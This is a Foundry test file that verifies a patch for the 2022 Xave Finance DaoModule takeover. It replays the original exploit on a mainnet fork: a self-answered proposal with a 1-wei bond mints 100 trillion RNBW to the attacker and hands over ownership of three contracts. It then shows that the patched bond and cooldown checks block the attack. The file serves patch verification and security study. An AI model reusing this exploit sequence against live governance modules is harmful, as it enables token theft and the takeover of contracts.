// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Xave Finance (Oct 2022) SafeSnap DaoModule takeover.
//
// The fix (patch/fix.diff): executeProposalWithIndex() no longer accepts an answer when
// minimumBond is 0 (`minBond == 0 ||` becomes `minBond > 0 &&`), and it refuses to run while
// questionCooldown is below 1 day, the window in which the Safe can still invalidate a bad
// proposal. The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/contracts/DaoModule.sol) compiled with the on-chain contract's exact compiler
// settings, immutables (executor, oracle) carried over; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-10-XaveFinance_exp --match-path test/XaveFinance_patch.sol -vv

enum Operation {
    Call,
    DelegateCall
}

interface IDaoModulePatched {
    function getTransactionHash(address to, uint256 value, bytes memory data, Operation operation, uint256 nonce)
        external
        view
        returns (bytes32);
    function executeProposalWithIndex(
        string memory proposalId,
        bytes32[] memory txHashes,
        address to,
        uint256 value,
        bytes memory data,
        Operation operation,
        uint256 txIndex
    ) external;
    function addProposal(string memory proposalId, bytes32[] memory txHashes) external;
    function buildQuestion(string memory proposalId, bytes32[] memory txHashes) external pure returns (string memory);
    function questionIds(bytes32) external view returns (bytes32);
    function markProposalAsInvalid(string memory proposalId, bytes32[] memory txHashes) external;
    function setMinimumBond(uint256 bond) external;
    function setQuestionCooldown(uint32 cooldown) external;
    function minimumBond() external view returns (uint256);
    function questionCooldown() external view returns (uint32);
    function questionTimeout() external view returns (uint32);
    function answerExpiration() external view returns (uint32);
}

interface IRealitioLike {
    function submitAnswer(bytes32 question_id, bytes32 answer, uint256 max_previous) external payable;
    function getFinalizeTS(bytes32 question_id) external view returns (uint32);
}

interface IOwnedToken {
    function owner() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
}

contract XaveFinancePatchTest is Test {
    IOwnedToken constant RNBW = IOwnedToken(0xE94B97b6b43639E238c851A7e693F50033EfD75C);
    IOwnedToken constant LPOP = IOwnedToken(0x6335A2E4a2E304401fcA4Fc0deafF066B813D055);
    IOwnedToken constant PRIMARY_BRIDGE = IOwnedToken(0x579270F151D142eb8BdC081043a983307Aa15786);
    IDaoModulePatched constant DAO_MODULE = IDaoModulePatched(0x8f9036732b9aa9b82D8F35e54B71faeb2f573E2F);
    IRealitioLike constant REALITIO = IRealitioLike(0x325a2e0F3CCA2ddbaeBB4DfC38Df8D19ca165b47);
    address constant SAFE = 0x7eaE370E6a76407C3955A2f0BBCA853C38e6454E;
    address constant ATTACKER_EOA = 0x0f44f3489D17e42ab13A6beb76E57813081fc1E2;
    address constant ATTACKER_CONTRACT = 0xE167cdAAc8718b90c03Cf2CB75DC976E24EE86D3;
    uint256 constant MINT_AMOUNT = 100_000_000_000_000_000_000_000_000_000_000; // 1e32 = 100T RNBW

    string constant PATCHED_RUNTIME = "patch/runtime/0x8f9036732b9aa9b82d8f35e54b71faeb2f573e2f.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 15_704_736);
        vm.label(address(RNBW), "RNBW_TOKEN");
        vm.label(address(LPOP), "LPOP_TOKEN");
        vm.label(address(PRIMARY_BRIDGE), "PRIMARY_BRIDGE");
        vm.label(address(DAO_MODULE), "DAO_MODULE");
        vm.label(address(REALITIO), "REALITIO");
        vm.label(SAFE, "XAVE_GNOSIS_SAFE_MULTISIG");
    }

    function _applyPatch() internal {
        vm.etch(address(DAO_MODULE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    // ---------------------------------------------------------------- the attack (from test/XaveFinance_exp.sol)

    function _mintData(address to, uint256 amount) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("mint(address,uint256)", to, amount);
    }

    function _ownershipData(address to) internal pure returns (bytes memory) {
        return abi.encodeWithSignature("transferOwnership(address)", to);
    }

    function _attackTxs() internal pure returns (address[4] memory targets, bytes[4] memory datas) {
        targets = [address(RNBW), address(RNBW), address(LPOP), address(PRIMARY_BRIDGE)];
        datas = [_mintData(ATTACKER_EOA, MINT_AMOUNT), _ownershipData(ATTACKER_EOA), _ownershipData(ATTACKER_EOA), _ownershipData(ATTACKER_EOA)];
    }

    /// Steps 1-3 of the PoC: register proposal "2", answer it TRUE for 1 wei, wait.
    function _prepareAttack() internal returns (bytes32[] memory txIDs) {
        (address[4] memory targets, bytes[4] memory datas) = _attackTxs();
        txIDs = new bytes32[](4);
        for (uint256 i = 0; i < 4; i++) {
            txIDs[i] = DAO_MODULE.getTransactionHash(targets[i], 0, datas[i], Operation.Call, i);
        }
        vm.deal(address(this), 1 ether);
        DAO_MODULE.addProposal("2", txIDs);
        bytes32 qID = DAO_MODULE.questionIds(keccak256(bytes(DAO_MODULE.buildQuestion("2", txIDs))));
        REALITIO.submitAnswer{value: 1}(qID, bytes32(uint256(1)), 0);
        vm.warp(block.timestamp + 24 * 60 * 60);
    }

    /// Step 4 of the PoC: the attacker contract executes the bundle in order 0..3.
    function _execute(bytes32[] memory txIDs, uint256 i) internal {
        (address[4] memory targets, bytes[4] memory datas) = _attackTxs();
        vm.prank(ATTACKER_CONTRACT);
        DAO_MODULE.executeProposalWithIndex("2", txIDs, targets[i], 0, datas[i], Operation.Call, i);
    }

    // ---------------------------------------------------------------- control + patched

    /// Control: the unpatched module mints 100T RNBW and hands over three contracts.
    function test_vulnerable_selfAnsweredProposalTakesOverSafe() public {
        uint256 supplyBefore = RNBW.totalSupply();
        bytes32[] memory txIDs = _prepareAttack();
        for (uint256 i = 0; i < 4; i++) {
            _execute(txIDs, i);
        }
        emit log_named_decimal_uint("vulnerable: attacker RNBW", RNBW.balanceOf(ATTACKER_EOA), 18);
        emit log_named_address("vulnerable: RNBW owner", RNBW.owner());
        assertEq(RNBW.balanceOf(ATTACKER_EOA), MINT_AMOUNT, "100T RNBW minted to the attacker");
        assertEq(RNBW.totalSupply(), supplyBefore + MINT_AMOUNT);
        assertEq(RNBW.owner(), ATTACKER_EOA);
        assertEq(LPOP.owner(), ATTACKER_EOA);
        assertEq(PRIMARY_BRIDGE.owner(), ATTACKER_EOA);
    }

    /// Patched: the same attack reverts at the bond check; nothing is minted or transferred.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = RNBW.totalSupply();
        bytes32[] memory txIDs = _prepareAttack();

        vm.expectRevert(bytes("Bond on question not high enough"));
        _execute(txIDs, 0);
        // The rest of the bundle cannot run either.
        for (uint256 i = 1; i < 4; i++) {
            vm.expectRevert(bytes("Bond on question not high enough"));
            _execute(txIDs, i);
        }

        emit log_named_decimal_uint("patched: attacker RNBW", RNBW.balanceOf(ATTACKER_EOA), 18);
        emit log_named_address("patched: RNBW owner", RNBW.owner());
        assertEq(RNBW.balanceOf(ATTACKER_EOA), 0, "nothing minted");
        assertEq(RNBW.totalSupply(), supplyBefore, "supply unchanged");
        assertEq(RNBW.owner(), SAFE, "Safe still owns RNBW");
        assertEq(LPOP.owner(), SAFE, "Safe still owns LPOP");
        assertEq(PRIMARY_BRIDGE.owner(), SAFE, "Safe still owns PrimaryBridge");
    }

    /// Patched: with a bond configured but the cooldown still 0, a properly bonded answer is
    /// refused too: the module will not execute without a veto window.
    function test_patched_zeroCooldownRefused() public {
        _applyPatch();
        vm.prank(SAFE);
        DAO_MODULE.setMinimumBond(1 ether);

        (bytes32[] memory txIDs, bytes memory data, address treasury) = _honestProposal("honest-0", 1 ether);
        vm.warp(block.timestamp + 2 days);
        vm.expectRevert(bytes("Cooldown too short"));
        DAO_MODULE.executeProposalWithIndex("honest-0", txIDs, address(RNBW), 0, data, Operation.Call, 0);
        assertEq(RNBW.balanceOf(treasury), 0);
    }

    // ---------------------------------------------------------------- functionality

    /// A governance proposal with a real bond executes once the Safe has configured the
    /// module; a 1-wei answer and an early execution are rejected.
    function test_patched_bondedProposalExecutesAfterCooldown() public {
        _applyPatch();
        vm.startPrank(SAFE);
        DAO_MODULE.setMinimumBond(1 ether);
        DAO_MODULE.setQuestionCooldown(1 days);
        vm.stopPrank();
        assertEq(DAO_MODULE.answerExpiration(), 7 days);

        (bytes32[] memory txIDs, bytes memory data, address treasury) = _honestProposal("honest-1", 1 ether);
        bytes32 qID = DAO_MODULE.questionIds(keccak256(bytes(DAO_MODULE.buildQuestion("honest-1", txIDs))));
        uint256 finalizeTs = REALITIO.getFinalizeTS(qID);

        // Still inside the cooldown: refused.
        vm.warp(finalizeTs + 1 days);
        vm.expectRevert(bytes("Wait for additional cooldown"));
        DAO_MODULE.executeProposalWithIndex("honest-1", txIDs, address(RNBW), 0, data, Operation.Call, 0);

        // After the cooldown: anyone can execute it, and the Safe mints as voted.
        vm.warp(finalizeTs + 1 days + 1);
        uint256 supplyBefore = RNBW.totalSupply();
        DAO_MODULE.executeProposalWithIndex("honest-1", txIDs, address(RNBW), 0, data, Operation.Call, 0);
        assertEq(RNBW.balanceOf(treasury), 1_000 ether, "proposal executed");
        assertEq(RNBW.totalSupply(), supplyBefore + 1_000 ether);

        // A 1-wei answer on another proposal is not enough once a bond is configured.
        (bytes32[] memory txIDs2, bytes memory data2,) = _honestProposal("cheap-1", 1);
        vm.warp(block.timestamp + 2 days);
        vm.expectRevert(bytes("Bond on question not high enough"));
        DAO_MODULE.executeProposalWithIndex("cheap-1", txIDs2, address(RNBW), 0, data2, Operation.Call, 0);
    }

    /// The cooldown is a real veto window: the Safe invalidates a bad (but bonded) proposal.
    function test_patched_safeCanVetoDuringCooldown() public {
        _applyPatch();
        vm.startPrank(SAFE);
        DAO_MODULE.setMinimumBond(1 ether);
        DAO_MODULE.setQuestionCooldown(1 days);
        vm.stopPrank();

        (bytes32[] memory txIDs, bytes memory data, address treasury) = _honestProposal("bad-1", 1 ether);
        vm.warp(block.timestamp + 1 hours); // answer final, cooldown running
        vm.prank(SAFE);
        DAO_MODULE.markProposalAsInvalid("bad-1", txIDs);

        vm.warp(block.timestamp + 2 days);
        vm.expectRevert(bytes("Proposal has been invalidated"));
        DAO_MODULE.executeProposalWithIndex("bad-1", txIDs, address(RNBW), 0, data, Operation.Call, 0);
        assertEq(RNBW.balanceOf(treasury), 0);
    }

    /// Registers a one-tx proposal (Safe mints 1,000 RNBW to a treasury) and answers it TRUE
    /// with the given bond.
    function _honestProposal(string memory id, uint256 bond)
        internal
        returns (bytes32[] memory txIDs, bytes memory data, address treasury)
    {
        treasury = makeAddr(string(abi.encodePacked("treasury-", id)));
        data = _mintData(treasury, 1_000 ether);
        txIDs = new bytes32[](1);
        txIDs[0] = DAO_MODULE.getTransactionHash(address(RNBW), 0, data, Operation.Call, 0);
        DAO_MODULE.addProposal(id, txIDs);
        bytes32 qID = DAO_MODULE.questionIds(keccak256(bytes(DAO_MODULE.buildQuestion(id, txIDs))));
        address voter = makeAddr(string(abi.encodePacked("voter-", id)));
        vm.deal(voter, bond);
        vm.prank(voter);
        REALITIO.submitAnswer{value: bond}(qID, bytes32(uint256(1)), 0);
    }
}
